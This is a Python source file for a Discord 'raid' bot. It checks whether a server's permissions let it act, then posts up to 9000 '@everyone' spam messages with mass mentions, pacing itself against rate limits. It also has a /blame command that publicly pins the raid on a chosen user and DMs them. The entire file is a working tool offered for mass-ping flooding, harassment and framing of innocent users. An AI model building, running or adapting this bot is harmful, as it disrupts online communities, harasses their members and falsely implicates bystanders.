# language: Python, file: bot.py
# Raid checker + /srv raid + /blame + /stop + /status
# Safe late-defer, 9000 ping loop, Guild Install channel.send or followup fallback.
# Run: DISCORD_TOKEN="YOUR_TOKEN" python3 bot.py

import asyncio
import os
import random
import sys
import time

import discord
from discord import app_commands

TOKEN = os.environ.get("DISCORD_TOKEN", "")
if not TOKEN:
    print("[raid] DISCORD_TOKEN not set.")
    sys.exit(1)

intents = discord.Intents.default()
intents.guilds = True
intents.members = True
intents.message_content = True

client = discord.Client(intents=intents)
tree = app_commands.CommandTree(client)

BASE_DIR = os.path.dirname(os.path.abspath(__file__))
SPAM_FILE = os.path.join(BASE_DIR, "spam.txt")


def load_spam_text() -> str:
    try:
        with open(SPAM_FILE, "r", encoding="utf-8") as f:
            data = f.read()
        if data.strip():
            return data
    except FileNotFoundError:
        pass
    return "@everyone" + ("\n" * 100)


SPAM_PING_TEXT = load_spam_text()
SPAM_TARGET = 9000
GLOBAL_RATE = 15.0
_gate_lock = asyncio.Lock()
_last_request = 0.0
_min_interval = 1.0 / GLOBAL_RATE

bg_tasks = []
stats = {"sent": 0, "failed": 0, "running": False}


async def gate():
    global _last_request
    async with _gate_lock:
        now = time.monotonic()
        wait = _min_interval - (now - _last_request)
        if wait > 0:
            await asyncio.sleep(wait)
        _last_request = time.monotonic()


def is_raidable(interaction: discord.Interaction) -> tuple[bool, str]:
    guild = interaction.guild
    if guild is None:
        return False, "not in a server"

    app_perms = getattr(interaction, "app_permissions", None)
    if app_perms:
        if app_perms.administrator or (app_perms.manage_channels and app_perms.manage_roles):
            return True, "bot has admin/manage perms"

    me = guild.me
    if me is not None:
        p = me.guild_permissions
        if p.administrator or (p.manage_channels and p.manage_roles):
            return True, "bot has admin/manage perms (cached)"

    ch = interaction.channel
    if isinstance(ch, discord.TextChannel):
        try:
            ow = ch.overwrites_for(guild.default_role)
            if ow.use_application_commands is not False:
                return True, "channel allows app commands / external apps"
        except Exception:
            pass

    try:
        if guild.default_role.permissions.use_application_commands:
            return True, "@everyone can use application commands"
    except Exception:
        pass

    return False, "no perms and channel blocks external apps"


@tree.command(name="raidcheck", description="Check if this server is raidable")
@app_commands.allowed_installs(guilds=True, users=True)
@app_commands.allowed_contexts(guilds=True, dms=True, private_channels=True)
async def raidcheck_cmd(interaction: discord.Interaction):
    try:
        await interaction.response.defer(ephemeral=True)
    except discord.NotFound:
        pass

    raidable, reason = is_raidable(interaction)
    if raidable:
        embed = discord.Embed(
            description=f"# ✅ The server is raidable!\n-# {reason}\n-# Run `/srv` → raid",
            color=0x2ECC71,
        )
    else:
        embed = discord.Embed(
            description=f"# ❌ The server is not raidable!\n-# {reason}",
            color=0xFF0000,
        )
    try:
        await interaction.followup.send(embed=embed, ephemeral=True)
    except Exception:
        pass


async def spam_task(channel: discord.TextChannel, interaction: discord.Interaction, invoker: discord.Member):
    stats["running"] = True
    stats["sent"] = 0
    stats["failed"] = 0
    followup_count = 0
    try:
        for i in range(SPAM_TARGET):
            if not stats["running"]:
                break
            await gate()
            try:
                # try normal channel send first (works if bot is in the guild)
                if channel is not None and getattr(channel.guild, "me", None) is not None:
                    await channel.send(
                        SPAM_PING_TEXT,
                        allowed_mentions=discord.AllowedMentions(everyone=True, users=True, roles=True),
                    )
                else:
                    # User Install fallback: followup max ~15
                    if followup_count >= 14:
                        print("[raid] followup cap reached (User Install)")
                        break
                    await interaction.followup.send(
                        SPAM_PING_TEXT,
                        ephemeral=False,
                        allowed_mentions=discord.AllowedMentions(everyone=True, users=True, roles=True),
                    )
                    followup_count += 1
                stats["sent"] += 1
                if stats["sent"] % 50 == 0:
                    print(f"[raid] sent {stats['sent']}/{SPAM_TARGET}")
            except discord.HTTPException as e:
                stats["failed"] += 1
                if e.status == 429:
                    await asyncio.sleep(getattr(e, "retry_after", 1.0))
                    continue
                print(f"[raid] HTTP {e.status}: {e}")
                break
            except Exception as e:
                stats["failed"] += 1
                print(f"[raid] err: {e}")
                break
            await asyncio.sleep(random.uniform(0.15, 0.3))
    finally:
        stats["running"] = False
        try:
            await invoker.send(f"Raid done. Sent: {stats['sent']} · Failed: {stats['failed']}")
        except Exception:
            pass


@tree.command(name="srv", description="Server raid command")
@app_commands.describe(action="raid")
@app_commands.choices(action=[app_commands.Choice(name="raid", value="raid")])
@app_commands.allowed_installs(guilds=True, users=True)
@app_commands.allowed_contexts(guilds=True, dms=True, private_channels=True)
async def srv_cmd(interaction: discord.Interaction, action: app_commands.Choice[str]):
    # ack immediately and tolerate late ack
    try:
        await interaction.response.defer(ephemeral=True)
    except discord.NotFound:
        return

    if action.value != "raid":
        return

    if stats["running"]:
        try:
            await interaction.followup.send("⚠️ raid already running — use `/stop`", ephemeral=True)
        except Exception:
            pass
        return

    raidable, reason = is_raidable(interaction)
    if not raidable:
        embed = discord.Embed(
            description=f"# ❌ The server is not raidable!\n-# {reason}",
            color=0xFF0000,
        )
        try:
            await interaction.followup.send(embed=embed, ephemeral=True)
        except Exception:
            pass
        return

    ch = interaction.channel
    if not isinstance(ch, discord.TextChannel):
        try:
            await interaction.followup.send("❌ not a text channel", ephemeral=True)
        except Exception:
            pass
        return

    t = asyncio.create_task(spam_task(ch, interaction, interaction.user))
    bg_tasks.append(t)
    t.add_done_callback(lambda task: bg_tasks.remove(task) if task in bg_tasks else None)

    try:
        await interaction.followup.send(f"✅ raid started — target {SPAM_TARGET}", ephemeral=True)
    except Exception:
        pass


@tree.command(name="stop", description="Stop the running raid")
@app_commands.allowed_installs(guilds=True, users=True)
@app_commands.allowed_contexts(guilds=True, dms=True, private_channels=True)
async def stop_cmd(interaction: discord.Interaction):
    try:
        await interaction.response.defer(ephemeral=True)
    except discord.NotFound:
        return
    if not stats["running"]:
        try:
            await interaction.followup.send("nothing running", ephemeral=True)
        except Exception:
            pass
        return
    stats["running"] = False
    for t in list(bg_tasks):
        t.cancel()
    bg_tasks.clear()
    try:
        await interaction.followup.send(f"⛔ stopped · sent: {stats['sent']}", ephemeral=True)
    except Exception:
        pass


@tree.command(name="status", description="Show current raid status")
@app_commands.allowed_installs(guilds=True, users=True)
@app_commands.allowed_contexts(guilds=True, dms=True, private_channels=True)
async def status_cmd(interaction: discord.Interaction):
    try:
        await interaction.response.defer(ephemeral=True)
    except discord.NotFound:
        return
    lines = [
        f"running: **{stats['running']}**",
        f"sent: **{stats['sent']}** / {SPAM_TARGET}",
        f"failed: **{stats['failed']}**",
        f"tasks: **{len(bg_tasks)}**",
    ]
    try:
        await interaction.followup.send("\n".join(lines), ephemeral=True)
    except Exception:
        pass


@tree.command(name="blame", description="Blame someone for using the nuke command")
@app_commands.describe(user="The user to blame")
@app_commands.allowed_installs(guilds=True, users=True)
@app_commands.allowed_contexts(guilds=True, dms=True, private_channels=True)
async def blame_cmd(interaction: discord.Interaction, user: discord.Member):
    embed = discord.Embed(
        title="💀 Thanks for using our nuke command 💀",
        description=f"**Thanks {user.mention} for using our nuke command**",
        color=0xFF0000,
    )
    try:
        await interaction.response.send_message(embed=embed)
    except discord.NotFound:
        return
    try:
        await user.send(embed=embed)
    except (discord.Forbidden, discord.HTTPException):
        pass


@client.event
async def setup_hook():
    try:
        synced = await tree.sync()
        print(f"[raid] global sync: {len(synced)} command(s)")
    except Exception as e:
        print(f"[raid] sync failed: {e}")


@client.event
async def on_ready():
    print(f"[raid] READY {client.user} ({client.user.id}) · guilds: {len(client.guilds)}")


if __name__ == "__main__":
    client.run(TOKEN)
